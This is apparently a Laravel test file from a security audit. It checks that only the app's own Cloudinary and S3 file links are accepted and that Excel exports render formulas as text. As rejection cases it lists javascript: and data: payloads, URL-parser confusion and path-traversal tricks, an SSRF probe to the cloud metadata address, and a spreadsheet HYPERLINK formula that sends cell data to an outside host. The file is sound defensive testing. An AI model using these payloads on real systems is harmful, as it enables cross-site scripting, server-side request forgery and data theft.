<?php

namespace Tests\Feature;

use App\Exports\ReporteExport;
use App\Models\Usuario;
use App\Support\UrlDeArchivo;
use App\Support\UrlsPermitidas;
use App\Support\VideosCloudinary;
use Illuminate\Database\Schema\Blueprint;
use Illuminate\Support\Facades\DB;
use Illuminate\Support\Facades\Route;
use Illuminate\Support\Facades\Schema;
use Maatwebsite\Excel\Facades\Excel;
use PhpOffice\PhpSpreadsheet\IOFactory;
use Tests\TestCase;

/** Enlaces de archivos y Excel (auditoría de seguridad, S12 y S16). */
class SoloArchivosNuestrosTest extends TestCase
{
    private const NUESTRO = 'https://res.cloudinary.com/lanube/image/upload/v1/decasa/facturas/x.jpg';

    protected function setUp(): void
    {
        parent::setUp();
        config(['services.cloudinary.cloud_name' => 'lanube']);
        // Una ruta cualquiera de la API: el filtro es de todas, no de una.
        Route::middleware('api')->any('/api/prueba-archivos', fn () => response()->json(['ok' => true]));
        Route::middleware('api')->any('/api/borradores-en-curso/una/prueba', fn () => response()->json(['ok' => true]));
    }

    private function mandar(array $datos)
    {
        return $this->postJson('/api/prueba-archivos', $datos);
    }

    public function test_que_enlace_es_nuestro(): void
    {
        foreach ([
            self::NUESTRO,
            'https://res.cloudinary.com/lanube/video/upload/so_0/v1/decasa/bocetos/v.mp4',
            'https://res.cloudinary.com/lanube/raw/upload/v1/decasa/facturas/abc.pdf',
        ] as $u) $this->assertTrue(UrlDeArchivo::esNuestro($u), $u);

        foreach ([
            'javascript:alert(1)//https://res.cloudinary.com/lanube/image/upload/x.jpg',
            'data:text/html,<script>1</script>',
            'http://res.cloudinary.com/lanube/image/upload/x.jpg',
            '//otro.com/x.jpg',
            'https://otro.com/x.jpg',
            'https://res.cloudinary.com.otro.com/lanube/image/upload/x.jpg',
            // PHP lee res.cloudinary.com; el navegador, otro.com.
            'https://otro.com\\@res.cloudinary.com/lanube/image/upload/x.jpg',
            'https://otro.com@res.cloudinary.com/lanube/image/upload/x.jpg',
            // De otra cuenta, o traído de otro sitio a través de la nuestra.
            'https://res.cloudinary.com/otranube/image/upload/x.jpg',
            'https://res.cloudinary.com/lanube/image/fetch/https://otro.com/x.jpg',
            'https://res.cloudinary.com/lanube/image/upload/../../../otranube/image/upload/x.jpg',
            'https://res.cloudinary.com/lanube/image/upload/%2e%2e/%2E%2e/x.jpg',
            self::NUESTRO . "\n",
        ] as $u) $this->assertFalse(UrlDeArchivo::esNuestro($u), $u);
    }

    public function test_se_revisa_donde_venga_y_se_dice_cual_fue(): void
    {
        $this->mandar(['foto_url' => self::NUESTRO, 'factura_fotos' => [self::NUESTRO], 'items' => [['boceto_urls' => [self::NUESTRO]]]])->assertOk();
        $this->mandar(['foto_url' => null, 'comprobante_fotos' => [], 'foto' => 'a1b2c3'])->assertOk();

        foreach (['foto_url', 'foto_url_2', 'firma_url', 'comprobante_url', 'declaracion_foto_url', 'portada_url'] as $campo) {
            $this->mandar([$campo => 'https://otro.com/x.jpg'])->assertStatus(422)->assertJsonValidationErrors($campo);
        }
        foreach (['factura_fotos', 'soportes', 'imagenes', 'fotos', 'boceto_urls', 'bocetos'] as $campo) {
            $r = $this->mandar([$campo => [self::NUESTRO, 'https://otro.com/x.jpg']])->assertStatus(422);
            $this->assertSame(["{$campo}.1"], array_keys($r->json('errors')));
        }
        $this->mandar(['orden' => ['items' => [['boceto_urls' => ['https://otro.com/x.jpg']]]]])->assertStatus(422);
        $this->putJson('/api/prueba-archivos', ['foto_url' => 'https://otro.com/x.jpg'])->assertStatus(422);
        $this->patchJson('/api/prueba-archivos', ['foto_url' => 'https://otro.com/x.jpg'])->assertStatus(422);
    }

    public function test_los_enlaces_de_verdad_y_los_textos_no_se_tocan(): void
    {
        $this->mandar([
            'maps_url' => 'https://maps.app.goo.gl/x', 'contacto_url' => 'https://ig.me/m/x', 'whatsapp_url' => 'https://wa.me/57300',
            'notas' => 'ver https://otro.com/x.jpg', 'factura' => 'FV: 12/3',
        ])->assertOk();
        // El respaldo de la orden a medio hacer trae fotos que solo están en el aparato.
        $this->putJson('/api/borradores-en-curso/una/prueba', ['foto_url' => 'blob:https://app/1'])->assertOk();
    }

    public function test_lo_que_ya_estaba_guardado_se_puede_volver_a_mandar(): void
    {
        Schema::create('ordenes', function (Blueprint $t) { $t->id(); $t->string('firma_url')->nullable(); $t->json('factura_fotos')->nullable(); });
        Schema::create('orden_items', function (Blueprint $t) { $t->id(); $t->text('boceto_fotos')->nullable(); });
        DB::table('ordenes')->insert([
            'firma_url' => 'https://viejo.com/firma.png',
            'factura_fotos' => json_encode(['https://viejo.com/uno.jpg', 'https://viejo.com/dos.jpg'], JSON_UNESCAPED_SLASHES),
        ]);
        DB::table('orden_items')->insert(['boceto_fotos' => json_encode(['https://viejo.com/boceto.jpg'])]);

        $this->mandar(['firma_url' => 'https://viejo.com/firma.png', 'factura_fotos' => ['https://viejo.com/dos.jpg', self::NUESTRO],
            'items' => [['boceto_urls' => ['https://viejo.com/boceto.jpg']]]])->assertOk();

        // Lo parecido no pasa, y uno nuevo no se cuela con uno viejo.
        $this->mandar(['factura_fotos' => ['https://viejo.com/uno']])->assertStatus(422);
        $this->mandar(['factura_fotos' => ['https://viejo.com/uno.jpg', 'https://otro.com/x.jpg']])->assertStatus(422);

        // Un enlace peligroso no pasa ni estando guardado.
        DB::table('ordenes')->insert(['firma_url' => 'javascript:alert(1)']);
        $this->mandar(['firma_url' => 'javascript:alert(1)'])->assertStatus(422);
    }

    public function test_sin_sesion_no_se_averigua_nada(): void
    {
        // Primero la sesión: si no, sin entrar se podría preguntar qué hay guardado.
        $this->postJson('/api/finanzas/gastos', ['comprobante_url' => 'https://otro.com/x.jpg'])->assertStatus(401);
        // Y un montón de enlaces ajenos se rechaza sin buscarlos uno por uno.
        DB::enableQueryLog();
        $this->mandar(['fotos' => array_map(fn ($i) => "https://otro.com/{$i}.jpg", range(1, 200))])->assertStatus(422);
        $this->assertCount(0, DB::getQueryLog());
    }

    public function test_la_salida_de_emergencia_deja_https_pero_no_javascript(): void
    {
        config(['services.cloudinary.solo_nuestra' => false]);
        $this->mandar(['foto_url' => 'https://otro.com/x.jpg'])->assertOk();
        foreach (['javascript:alert(1)', ' JavaScript:alert(1)', "java\nscript:alert(1)", 'data:text/html,x', '//otro.com/x', '/\\otro.com/x', 'http://otro.com/x'] as $u) {
            $this->mandar(['foto_url' => $u])->assertStatus(422);
        }
    }

    public function test_lo_que_el_servidor_descarga_para_un_pdf(): void
    {
        $this->assertTrue(UrlsPermitidas::esFoto(self::NUESTRO));
        $this->assertFalse(UrlsPermitidas::esFoto('https://balde-ajeno.s3.amazonaws.com/x.png'));
        $this->assertFalse(UrlsPermitidas::esFoto('https://res.cloudinary.com/lanube/image/fetch/http://169.254.169.254/x'));
        config(['filesystems.disks.s3.bucket' => 'mio']);
        $this->assertTrue(UrlsPermitidas::esFoto('https://mio.s3.us-east-1.amazonaws.com/x.png'));
        $this->assertFalse(UrlsPermitidas::esFoto('https://ajeno-mio.s3.amazonaws.com/x.png'));

        $this->assertTrue(VideosCloudinary::esVideoSubido('https://res.cloudinary.com/lanube/video/upload/v1/x.mp4'));
        $this->assertFalse(VideosCloudinary::esVideoSubido(self::NUESTRO));
        $this->assertFalse(VideosCloudinary::esVideoSubido('https://otro.com\\@res.cloudinary.com/lanube/video/upload/x.mp4'));
    }

    public function test_un_nombre_con_igual_sale_como_texto_en_el_excel(): void
    {
        $formula = '=HYPERLINK("https://otro.com/?d="&B3,"Ver")';
        $crudo = Excel::raw(new ReporteExport(collect([[$formula, 1500.5, '2026-12-01', '+57 300', '=']]), ['Cliente', 'Total', 'Fecha', 'Tel', 'Nota'], 'Clientes', ['=1+1', 1500.5], 'Período'), \Maatwebsite\Excel\Excel::XLSX);
        $ruta = tempnam(sys_get_temp_dir(), 'xls');
        file_put_contents($ruta, $crudo);
        $hoja = IOFactory::createReader('Xlsx')->load($ruta)->getActiveSheet();
        unlink($ruta);

        $this->assertSame($formula, $hoja->getCell('A3')->getValue());
        $this->assertSame('s', $hoja->getCell('A3')->getDataType());
        $this->assertTrue($hoja->getStyle('A3')->getQuotePrefix());
        $this->assertSame('s', $hoja->getCell('A4')->getDataType());
        $this->assertSame('n', $hoja->getCell('B3')->getDataType(), 'la plata sigue siendo número');
        $this->assertSame(1500.5, $hoja->getCell('B3')->getValue());
    }
}
